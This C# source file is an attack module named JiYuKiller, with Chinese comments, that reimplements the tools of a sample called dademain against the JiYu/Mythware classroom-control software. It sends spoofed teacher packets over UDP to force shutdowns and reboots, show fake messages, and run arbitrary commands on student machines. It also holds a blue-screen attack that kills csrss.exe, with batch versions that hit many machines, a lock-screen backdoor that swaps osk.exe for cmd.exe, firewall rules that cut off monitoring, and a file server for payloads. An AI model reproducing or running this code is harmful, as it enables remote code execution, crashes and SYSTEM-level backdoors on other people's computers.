using System.Diagnostics;
using System.Net;
using System.Security.Principal;
using System.Text;
using JiYuKiller.Core.Protocol;

namespace JiYuKiller.Core.Attack;

// ============================================================================
// dademain.exe 样本工具集落地（自研实现）。
// 逆向依据：
//   _analysis\04-dademain-re.md         —— dademain 20 工具清单、hack.bat/setup.bat 投递链
//   _analysis\_readme_extracted.html    —— 样本内置说明书（发送命令无回显、20 秒间隔限制等）
//   _analysis\10-dademain-tools.md      —— 本模块配套报告（udpatk 逆向细节、对应表）
//   udpatk.exe 提取物（_analysis\_out_lzma_main.bin @0x4171F8，UPX LZMA，解出 0x1E9A03 字节）
// 协议构造统一复用 JiYuPacket（DMOC 头 + 极域 V6.0 模板），发送走 UDP 4705 主通道。
// ============================================================================

/// <summary>内部公共小工具：管理员判断 + 静默进程执行。</summary>
internal static class DademainCommon
{
    /// <summary>当前进程是否以管理员身份运行。</summary>
    internal static bool IsAdmin()
    {
        try
        {
            return new WindowsPrincipal(WindowsIdentity.GetCurrent())
                .IsInRole(WindowsBuiltInRole.Administrator);
        }
        catch { return false; }
    }

    /// <summary>静默执行外部命令，返回 (退出码, stdout+stderr)。</summary>
    internal static (int ExitCode, string Output) RunQuiet(string fileName, string arguments)
    {
        try
        {
            using var p = new Process
            {
                StartInfo = new ProcessStartInfo
                {
                    FileName = fileName,
                    Arguments = arguments,
                    UseShellExecute = false,
                    CreateNoWindow = true,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                },
            };
            p.Start();
            string outp = p.StandardOutput.ReadToEnd();
            string err = p.StandardError.ReadToEnd();
            p.WaitForExit();
            return (p.ExitCode, (outp + "\n" + err).Trim());
        }
        catch (Exception ex)
        {
            return (-1, ex.Message);
        }
    }
}

/// <summary>
/// A. 极域 UDP 打击集 —— 对应 dademain 重放攻击组：关机打击 / 重启打击 / 蓝屏打击 /
///    发送消息（伪造教师消息）/ 发送命令（远程执行 cmd，无回显）。
/// 原理：学生端对 DMOC 包只校验字段合法性、不校验 socket 源地址，因此伪造"教师IP"字段
/// 直接向学生机 UDP 4705 发包即可被当作教师指令执行（与 udpatk 同款模板，见配套报告）。
/// 注意：发送命令通道有 20 秒间隔限制（dademain 说明书 FAQ[1]），连续高频投递可能被丢弃。
/// </summary>
public static class UdpAtk
{
    /// <summary>极域学生端主通道端口（DMOC/COMD 重放目标）。</summary>
    public const int DefaultPort = JiYuPacket.PortMain;   // 4705

    /// <summary>学生端对"发送命令"的节流间隔（毫秒）。批量 ExecCmd 建议按此限速。</summary>
    public const int MinExecIntervalMs = 20000;

    /// <summary>关机提示文案（udpatk 提取模板 @0x118A04，UTF-16LE）。</summary>
    public const string MsgShutdown = "教师将关闭您的计算机";

    /// <summary>重启提示文案（udpatk 提取模板 @0x1187A4，UTF-16LE）。</summary>
    public const string MsgReboot = "教师将重启您的计算机";

    /// <summary>远程命令承载路径（udpatk -c 模板 @0x1183C0 body+0x20 提取值）。</summary>
    public const string RemoteCmdPath = @"C:\Windows\system32\cmd.exe";

    /// <summary>
    /// 蓝屏候选命令 ①（当前 BlueScreen 采用）：
    /// 强杀关键进程 csrss.exe → Windows 触发 bugcheck 0xF4 CRITICAL_OBJECT_TERMINATION 蓝屏。
    /// 前提：命令以管理员/系统权限执行（极域学生端通常以高权限运行，满足条件）。
    /// 选型依据：udpatk 中未提取到任何蓝屏专用 payload——解出的镜像里只有 4 个 DMOC 模板
    /// （msg/cmd/reboot/shutdown），全镜像亦无 csrss/taskkill/BSOD/bugcheck/NotMyFault 字符串；
    /// Windows 系统目录下也不存在可"合法触发蓝屏"的自带命令，故走 ExecCmd 投递本命令。
    /// </summary>
    public const string BlueScreenKillCsrss = "taskkill /f /im csrss.exe";

    /// <summary>
    /// 蓝屏候选命令 ②（备选，未默认采用）：
    /// 无限循环杀 csrss——针对一次 kill 未触发蓝屏的旧系统/加固环境兜底。
    /// 切换方式：BlueScreen/BlueScreenAll 内改传本常量即可。
    /// </summary>
    public const string BlueScreenKillCsrssLoop = "for /l %a in (1,0,1) do taskkill /f /im csrss.exe";

    private static void SendDmoc(string studentIp, byte[] packet)
        => JiYuPacket.SendUdp(packet, studentIp, DefaultPort);

    private static void SendDmocBulk(IEnumerable<string> studentIps, byte[] packet)
    {
        foreach (var ip in studentIps) JiYuPacket.SendUdp(packet, ip, DefaultPort);
    }

    /// <summary>关机打击（DMOC 0x22A，cmdId 0x14|强制标志）。</summary>
    /// <param name="teacherIp">伪造的教师 IP（写入包内教师IP字段，学生端不校验源地址）。</param>
    /// <param name="studentIp">目标学生机 IP。</param>
    /// <param name="countdownSeconds">倒计时秒数；udpatk 提取模板为 15（0x0F），传 0 立即关机。</param>
    public static void PowerOff(string teacherIp, string studentIp, uint countdownSeconds = 15)
        => SendDmoc(studentIp,
            JiYuPacket.BuildPower(JiYuPacket.CmdShutdown, teacherIp, countdownSeconds, MsgShutdown, force: true));

    /// <summary>重启打击（DMOC 0x22A，cmdId 0x13|强制标志）。</summary>
    public static void Reboot(string teacherIp, string studentIp, uint countdownSeconds = 15)
        => SendDmoc(studentIp,
            JiYuPacket.BuildPower(JiYuPacket.CmdRestart, teacherIp, countdownSeconds, MsgReboot, force: true));

    /// <summary>伪造教师消息（DMOC 0x39E，category 0x800，cmdId 0x05，学生右下角弹教师消息）。</summary>
    public static void FakeMessage(string teacherIp, string studentIp, string text)
        => SendDmoc(studentIp, JiYuPacket.BuildMessage(teacherIp, text));

    /// <summary>
    /// 远程执行命令（DMOC 0x36E，cmdId 0x0F，无回显）。
    /// 布局与 udpatk -c 提取模板一致：命令路径 = cmd.exe，cmdline 写入参数区，
    /// 学生端 CreateProcessW 执行 "cmd.exe /c &lt;cmdline&gt;"。受 20 秒间隔限制。
    /// </summary>
    public static void ExecCmd(string teacherIp, string studentIp, string cmdline)
        => SendDmoc(studentIp, JiYuPacket.BuildRemoteRun(teacherIp, RemoteCmdPath, "/c " + cmdline));

    /// <summary>蓝屏打击：经 ExecCmd 通道投递强杀 csrss 命令（bugcheck 0xF4）。</summary>
    public static void BlueScreen(string teacherIp, string studentIp)
        => ExecCmd(teacherIp, studentIp, BlueScreenKillCsrss);

    // ---- 批量版本（逐 IP 循环发送；不同学生互不影响，同一学生的 20 秒限制由调用方按 MinExecIntervalMs 控制）----

    /// <summary>批量关机。</summary>
    public static void PowerOffAll(string teacherIp, IEnumerable<string> studentIps, uint countdownSeconds = 15)
        => SendDmocBulk(studentIps,
            JiYuPacket.BuildPower(JiYuPacket.CmdShutdown, teacherIp, countdownSeconds, MsgShutdown, force: true));

    /// <summary>批量重启。</summary>
    public static void RebootAll(string teacherIp, IEnumerable<string> studentIps, uint countdownSeconds = 15)
        => SendDmocBulk(studentIps,
            JiYuPacket.BuildPower(JiYuPacket.CmdRestart, teacherIp, countdownSeconds, MsgReboot, force: true));

    /// <summary>批量伪造教师消息。</summary>
    public static void FakeMessageAll(string teacherIp, IEnumerable<string> studentIps, string text)
        => SendDmocBulk(studentIps, JiYuPacket.BuildMessage(teacherIp, text));

    /// <summary>批量远程执行命令（无回显，注意 20 秒间隔限制）。</summary>
    public static void ExecCmdAll(string teacherIp, IEnumerable<string> studentIps, string cmdline)
        => SendDmocBulk(studentIps, JiYuPacket.BuildRemoteRun(teacherIp, RemoteCmdPath, "/c " + cmdline));

    /// <summary>批量蓝屏。</summary>
    public static void BlueScreenAll(string teacherIp, IEnumerable<string> studentIps)
        => ExecCmdAll(teacherIp, studentIps, BlueScreenKillCsrss);
}

/// <summary>
/// B. 锁屏后门：把 osk.exe（屏幕键盘）替换为 cmd.exe —— 对应 dademain setup.bat 后门。
/// 部署后在锁屏界面（Win+L）点"辅助功能→屏幕键盘"即可弹出 System 权限 cmd。
/// 流程等价于 setup.bat 的 takeown+icacls 思路：备份 → 夺权 → 删除 → 复制 cmd.exe 覆盖。
/// 需要管理员权限。目标 64 位系统时使用 System32 里的 64 位 osk.exe（锁屏实际启动的那个）；
/// 本进程为 32 位（WOW64）时经 Sysnative 别名直通真实 System32 以避免文件重定向，
/// 并以 SysWOW64 为回退（File.Exists 双路径探测）。
/// </summary>
public static class OskBackdoor
{
    public const string OskFileName = "osk.exe";
    public const string BackupSuffix = ".jyk.bak";

    /// <summary>当前进程是否以管理员身份运行。</summary>
    public static bool IsAdmin() => DademainCommon.IsAdmin();

    /// <summary>
    /// 解析 osk.exe 所在目录（锁屏"屏幕键盘"实际使用的那一个）。
    /// 64 位 OS：优先 System32（64 位 osk）；32 位进程经 Sysnative 直通；SysWOW64 仅作回退。
    /// 32 位 OS：只有 System32。
    /// </summary>
    public static string ResolveOskDir()
    {
        string win = Environment.GetFolderPath(Environment.SpecialFolder.Windows);
        string sys32 = Path.Combine(win, "System32");
        if (Environment.Is64BitOperatingSystem)
        {
            string real32 = Environment.Is64BitProcess ? sys32 : Path.Combine(win, "Sysnative");
            if (File.Exists(Path.Combine(real32, OskFileName))) return real32;
            string syswow = Path.Combine(win, "SysWOW64");
            if (File.Exists(Path.Combine(syswow, OskFileName))) return syswow;
            return real32;
        }
        return sys32;
    }

    /// <summary>安装后门：备份 osk.exe → takeown/icacls 夺权 → 删除 → 复制 cmd.exe 覆盖。返回 (成功, 日志)。</summary>
    public static (bool ok, string log) Install()
    {
        if (!DademainCommon.IsAdmin())
            return (false, "失败：需要管理员权限（当前进程非 Administrator）。");

        string dir = ResolveOskDir();
        string osk = Path.Combine(dir, OskFileName);
        string bak = osk + BackupSuffix;
        string cmd = Path.Combine(dir, "cmd.exe");
        if (!File.Exists(osk)) return (false, $"失败：未找到 {osk}。");
        if (!File.Exists(cmd)) return (false, $"失败：未找到 {cmd}。");

        if (IsInstalled())
            return (true, $"后门已处于安装状态（{bak} 存在或 osk.exe 与 cmd.exe 等大），跳过。");

        var sb = new StringBuilder();
        try
        {
            if (!File.Exists(bak))
            {
                File.Copy(osk, bak);
                sb.AppendLine($"备份原文件：{osk} → {bak}");
            }
            else
            {
                sb.AppendLine($"备份已存在，跳过备份：{bak}");
            }

            var (c1, o1) = DademainCommon.RunQuiet("takeown.exe", $"/f \"{osk}\"");
            sb.AppendLine($"takeown exit={c1}：{o1}");
            var (c2, o2) = DademainCommon.RunQuiet("icacls.exe", $"\"{osk}\" /grant *S-1-5-32-544:F");
            sb.AppendLine($"icacls exit={c2}：{o2}");

            if (File.Exists(osk)) File.Delete(osk);
            File.Copy(cmd, osk);
            sb.AppendLine($"覆盖完成：{osk} ← {cmd}");
            sb.AppendLine("效果：锁屏(Win+L)→辅助功能→屏幕键盘→弹出 System 权限 cmd。");
            return (true, sb.ToString());
        }
        catch (Exception ex)
        {
            sb.AppendLine($"异常：{ex.Message}");
            return (false, sb.ToString());
        }
    }

    /// <summary>还原：删除被替换的 osk.exe，把 .jyk.bak 移回原位。返回 (成功, 日志)。</summary>
    public static (bool ok, string log) Restore()
    {
        if (!DademainCommon.IsAdmin())
            return (false, "失败：需要管理员权限（当前进程非 Administrator）。");

        string dir = ResolveOskDir();
        string osk = Path.Combine(dir, OskFileName);
        string bak = osk + BackupSuffix;
        if (!File.Exists(bak)) return (false, $"失败：未找到备份 {bak}（后门可能未安装）。");

        var sb = new StringBuilder();
        try
        {
            if (File.Exists(osk))
            {
                DademainCommon.RunQuiet("takeown.exe", $"/f \"{osk}\"");
                DademainCommon.RunQuiet("icacls.exe", $"\"{osk}\" /grant *S-1-5-32-544:F");
                File.Delete(osk);
                sb.AppendLine($"已删除被替换文件：{osk}");
            }
            File.Move(bak, osk);
            sb.AppendLine($"还原完成：{bak} → {osk}");
            return (true, sb.ToString());
        }
        catch (Exception ex)
        {
            sb.AppendLine($"异常：{ex.Message}");
            return (false, sb.ToString());
        }
    }

    /// <summary>判断后门是否处于安装状态：备份存在，或 osk.exe 与 cmd.exe 大小一致（被覆盖特征）。</summary>
    public static bool IsInstalled()
    {
        string dir = ResolveOskDir();
        string osk = Path.Combine(dir, OskFileName);
        string bak = osk + BackupSuffix;
        string cmd = Path.Combine(dir, "cmd.exe");
        if (File.Exists(bak)) return true;
        try
        {
            return File.Exists(osk) && File.Exists(cmd)
                && new FileInfo(osk).Length == new FileInfo(cmd).Length;
        }
        catch { return false; }
    }
}

/// <summary>
/// C. 防火墙脱控 —— 对应 dademain"一键脱控/恢复极域" + udpatk -e break / -e continue。
/// 组合拳：
///   1) 确保 Windows 防火墙服务可用并启用（udpatk -e break 原法：sc config MpsSvc / net start MpsSvc /
///      netsh advfirewall set allprofiles state on，否则 block 规则不生效）；
///   2) 把极域安装器自带的放行规则 "StudentMain.exe" 直接改成 block（udpatk 原法）；
///   3) 新增 JYK-Block-* 规则：出站拦截 StudentMain.exe + 两条入站 UDP 7000-7010 拦截（任务指定）。
/// Restore 全部撤销：StudentMain.exe 规则改回 allow，并删除所有 JYK-Block-* 规则。
/// 需要管理员权限。
/// </summary>
public static class FirewallTools
{
    /// <summary>本模块新增防火墙规则名前缀（Restore 按此前缀枚举删除）。</summary>
    public const string RulePrefix = "JYK-Block-";

    /// <summary>出站拦截规则：program=StudentMain.exe dir=out action=block。</summary>
    public const string RuleOut = "JYK-Block-JiYu-Out";

    /// <summary>入站拦截规则 1：UDP remoteport 7000-7010（拦截教师端 7000-7010 源端口流量）。</summary>
    public const string RuleInUdpRemote = "JYK-Block-JiYu-InUdpRemote";

    /// <summary>入站拦截规则 2：UDP localport 7000-7010（拦截本机 7000-7010 监听端口流量）。</summary>
    public const string RuleInUdpLocal = "JYK-Block-JiYu-InUdpLocal";

    /// <summary>极域安装器自带的防火墙规则名（udpatk -e break 直接 set 此规则 action=block）。</summary>
    public const string JiYuInstallerRule = "StudentMain.exe";

    /// <summary>
    /// 自动探测 StudentMain.exe 路径：
    /// C:\Program Files\[Mythware|e-Learning Class] 与 C:\Program Files (x86)\[...] 下递归搜索（限 2 层）。
    /// </summary>
    public static string? FindStudentMain()
    {
        foreach (var baseDir in new[]
        {
            Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles),
            Environment.GetFolderPath(Environment.SpecialFolder.ProgramFilesX86),
        })
        {
            if (string.IsNullOrEmpty(baseDir)) continue;
            foreach (var vendor in new[] { "Mythware", "e-Learning Class" })
            {
                string root = Path.Combine(baseDir, vendor);
                if (!Directory.Exists(root)) continue;
                string? found = SearchDepth(root, 2);
                if (found != null) return found;
            }
        }
        return null;
    }

    private static string? SearchDepth(string dir, int depth)
    {
        string exe = Path.Combine(dir, "StudentMain.exe");
        if (File.Exists(exe)) return exe;
        if (depth <= 0) return null;
        try
        {
            foreach (var sub in Directory.GetDirectories(dir))
            {
                string? r = SearchDepth(sub, depth - 1);
                if (r != null) return r;
            }
        }
        catch { /* 无权限目录跳过 */ }
        return null;
    }

    /// <summary>脱控：启用防火墙 + 拦截极域流量。返回 (成功, 日志)。</summary>
    public static (bool ok, string log) Disconnect()
    {
        var sb = new StringBuilder();
        bool ok = true;

        void Run(string file, string args, string desc, bool critical)
        {
            var (c, o) = DademainCommon.RunQuiet(file, args);
            sb.AppendLine($"[{desc}] exit={c} :: {file} {args}");
            if (c != 0 && critical)
            {
                ok = false;
                if (o.Length > 0) sb.AppendLine("  " + o);
            }
        }

        // udpatk -e break 原法：先保证防火墙在跑，否则 block 规则不生效
        Run("sc.exe", "config MpsSvc start= auto", "防火墙服务设为自启", critical: false);
        Run("net.exe", "start MpsSvc", "启动防火墙服务（已启动时 exit≠0 属正常）", critical: false);
        Run("netsh.exe", "advfirewall set allprofiles state on", "启用防火墙", critical: false);

        // 极域自带放行规则改 block（规则不存在时 exit≠0 属正常，下面会补新增规则）
        Run("netsh.exe", $"advfirewall firewall set rule name=\"{JiYuInstallerRule}\" new action=block",
            "极域自带规则 StudentMain.exe 改 block", critical: false);

        // 任务指定：出站程序级拦截
        string? exe = FindStudentMain();
        if (exe != null)
        {
            Run("netsh.exe", $"advfirewall firewall add rule name=\"{RuleOut}\" dir=out program=\"{exe}\" action=block",
                $"新增出站拦截 {RuleOut}（program={exe}）", critical: true);
        }
        else
        {
            sb.AppendLine("未找到 StudentMain.exe（Mythware/e-Learning Class 目录 2 层内），跳过出站程序规则。");
            ok = false;
        }

        // 任务指定：两条入站 UDP 7000-7010 拦截（remoteport 与 localport 各一条）
        Run("netsh.exe", $"advfirewall firewall add rule name=\"{RuleInUdpRemote}\" dir=in protocol=udp remoteport=7000-7010 action=block",
            $"新增入站拦截 {RuleInUdpRemote}", critical: true);
        Run("netsh.exe", $"advfirewall firewall add rule name=\"{RuleInUdpLocal}\" dir=in protocol=udp localport=7000-7010 action=block",
            $"新增入站拦截 {RuleInUdpLocal}", critical: true);

        return (ok, sb.ToString());
    }

    /// <summary>恢复：极域规则改回 allow，删除全部 JYK-Block-* 规则。返回 (成功, 日志)。</summary>
    public static (bool ok, string log) Restore()
    {
        var sb = new StringBuilder();
        bool ok = true;

        var (c0, o0) = DademainCommon.RunQuiet("netsh.exe",
            $"advfirewall firewall set rule name=\"{JiYuInstallerRule}\" new action=allow");
        sb.AppendLine($"[极域规则 {JiYuInstallerRule} 还原 allow] exit={c0}");

        var (c1, o1) = DademainCommon.RunQuiet("netsh.exe", "advfirewall firewall show rule name=all");
        var names = new List<string>();
        foreach (string raw in o1.Split('\n'))
        {
            string line = raw.Trim();
            foreach (var tag in new[] { "规则名称:", "Rule Name:" })
            {
                int i = line.IndexOf(tag, StringComparison.Ordinal);
                if (i < 0) continue;
                string name = line[(i + tag.Length)..].Trim();
                if (name.StartsWith(RulePrefix, StringComparison.Ordinal) && !names.Contains(name))
                    names.Add(name);
                break;
            }
        }

        if (names.Count == 0)
        {
            sb.AppendLine($"未发现 {RulePrefix}* 规则（可能未执行过 Disconnect，或规则已被手动删除）。");
            return (true, sb.ToString());
        }
        foreach (var name in names)
        {
            var (dc, dout) = DademainCommon.RunQuiet("netsh.exe", $"advfirewall firewall delete rule name=\"{name}\"");
            sb.AppendLine($"[删除 {name}] exit={dc}");
            if (dc != 0)
            {
                ok = false;
                if (dout.Length > 0) sb.AppendLine("  " + dout);
            }
        }
        return (ok, sb.ToString());
    }
}

/// <summary>
/// D. 内置 HTTP 文件服务器 —— 对应 dademain 内置 miniweb.exe（默认 8000 端口托管 shell.exe）。
/// HttpListener 实现，仅 GET：文件流返回（ContentType 按扩展名），目录请求列简单 HTML。
/// 路径安全：Path.GetFullPath 归一化后校验必须在 rootDir 内，拒绝 ../ 逃逸。
/// 生命周期：Start 返回 IDisposable，Dispose 即停止监听。
/// 注意：非管理员运行监听 http://+:port/ 需先授权 URL ACL（netsh http add urlacl）。
/// </summary>
public static class MiniWeb
{
    /// <summary>启动文件服务器。rootDir 为共享根目录；返回的 IDisposable Dispose 即停止。</summary>
    public static IDisposable Start(string rootDir, int port, out string url, Action<string>? log = null)
    {
        var server = new Server(rootDir, port, log);
        url = server.Prefix;
        return server;
    }

    private sealed class Server : IDisposable
    {
        private readonly HttpListener _listener = new();
        private readonly string _rootFull;
        private readonly Action<string>? _log;
        private readonly CancellationTokenSource _cts = new();
        private Task? _loop;

        public string Prefix { get; }

        public Server(string rootDir, int port, Action<string>? log)
        {
            _rootFull = Path.GetFullPath(rootDir);
            _log = log;
            Prefix = $"http://+:{port}/";
            _listener.Prefixes.Add(Prefix);
            _listener.Start();
            _loop = Task.Run(Loop);
            Log($"MiniWeb 启动：{Prefix} 根目录 {_rootFull}");
        }

        private async Task Loop()
        {
            while (!_cts.IsCancellationRequested)
            {
                HttpListenerContext ctx;
                try { ctx = await _listener.GetContextAsync().ConfigureAwait(false); }
                catch (Exception) { break; }   // Stop/Close 时退出
                try { await HandleAsync(ctx).ConfigureAwait(false); }
                catch (Exception ex) { Log($"处理异常: {ex.Message}"); }
            }
        }

        private async Task HandleAsync(HttpListenerContext ctx)
        {
            var req = ctx.Request;
            var resp = ctx.Response;
            string client = req.RemoteEndPoint?.ToString() ?? "?";
            string path = req.Url?.LocalPath ?? "/";

            if (!string.Equals(req.HttpMethod, "GET", StringComparison.OrdinalIgnoreCase))
            {
                resp.StatusCode = 405;
                Log($"[{client}] {req.HttpMethod} {path} → 405（仅允许 GET）");
                resp.Close();
                return;
            }

            string rel = Uri.UnescapeDataString(path).TrimStart('/');
            string full = Path.GetFullPath(Path.Combine(_rootFull, rel));
            if (!IsUnderRoot(full))
            {
                resp.StatusCode = 403;
                Log($"[{client}] {path} → 403（目录穿越被拒）");
                resp.Close();
                return;
            }

            if (Directory.Exists(full))
            {
                byte[] html = Encoding.UTF8.GetBytes(BuildListing(rel, full));
                resp.StatusCode = 200;
                resp.ContentType = "text/html; charset=utf-8";
                resp.ContentLength64 = html.Length;
                await resp.OutputStream.WriteAsync(html).ConfigureAwait(false);
                resp.Close();
                Log($"[{client}] {path} → 200 目录列表");
                return;
            }

            if (!File.Exists(full))
            {
                resp.StatusCode = 404;
                Log($"[{client}] {path} → 404");
                resp.Close();
                return;
            }

            resp.StatusCode = 200;
            resp.ContentType = ContentTypeFor(full);
            resp.ContentLength64 = new FileInfo(full).Length;
            using (var fs = File.OpenRead(full))
                await fs.CopyToAsync(resp.OutputStream).ConfigureAwait(false);
            resp.Close();
            Log($"[{client}] {path} → 200 {resp.ContentType} {resp.ContentLength64}B");
        }

        private bool IsUnderRoot(string full)
        {
            string root = _rootFull.TrimEnd(Path.DirectorySeparatorChar);
            return string.Equals(full, root, StringComparison.OrdinalIgnoreCase)
                || full.StartsWith(root + Path.DirectorySeparatorChar, StringComparison.OrdinalIgnoreCase);
        }

        private static string BuildListing(string rel, string dir)
        {
            var sb = new StringBuilder();
            sb.Append("<!DOCTYPE html><html><head><meta charset=\"utf-8\"><title>")
              .Append(WebUtility.HtmlEncode(rel)).Append("</title></head><body>");
            sb.Append("<h2>Index of /").Append(WebUtility.HtmlEncode(rel)).Append("</h2><ul>");
            if (rel.Length > 0)
                sb.Append("<li>[DIR] <a href=\"../\">../</a></li>");
            foreach (var d in Directory.GetDirectories(dir).OrderBy(x => x, StringComparer.OrdinalIgnoreCase))
            {
                string name = Path.GetFileName(d);
                sb.Append("<li>[DIR] <a href=\"").Append(WebUtility.HtmlEncode(name)).Append("/\">")
                  .Append(WebUtility.HtmlEncode(name)).Append("/</a></li>");
            }
            foreach (var f in Directory.GetFiles(dir).OrderBy(x => x, StringComparer.OrdinalIgnoreCase))
            {
                string name = Path.GetFileName(f);
                sb.Append("<li><a href=\"").Append(WebUtility.HtmlEncode(name)).Append("\">")
                  .Append(WebUtility.HtmlEncode(name)).Append("</a></li>");
            }
            sb.Append("</ul></body></html>");
            return sb.ToString();
        }

        private static string ContentTypeFor(string path) => Path.GetExtension(path).ToLowerInvariant() switch
        {
            ".html" or ".htm" => "text/html; charset=utf-8",
            ".css" => "text/css; charset=utf-8",
            ".js" => "application/javascript; charset=utf-8",
            ".json" => "application/json; charset=utf-8",
            ".txt" or ".log" => "text/plain; charset=utf-8",
            ".xml" => "application/xml",
            ".png" => "image/png",
            ".jpg" or ".jpeg" => "image/jpeg",
            ".gif" => "image/gif",
            ".ico" => "image/x-icon",
            ".svg" => "image/svg+xml",
            ".pdf" => "application/pdf",
            ".zip" => "application/zip",
            _ => "application/octet-stream",
        };

        private void Log(string msg) => _log?.Invoke(msg);

        public void Dispose()
        {
            _cts.Cancel();
            try { _listener.Stop(); } catch { }
            try { _listener.Close(); } catch { }
            try { _cts.Dispose(); } catch { }
            Log("MiniWeb 已停止。");
        }
    }
}
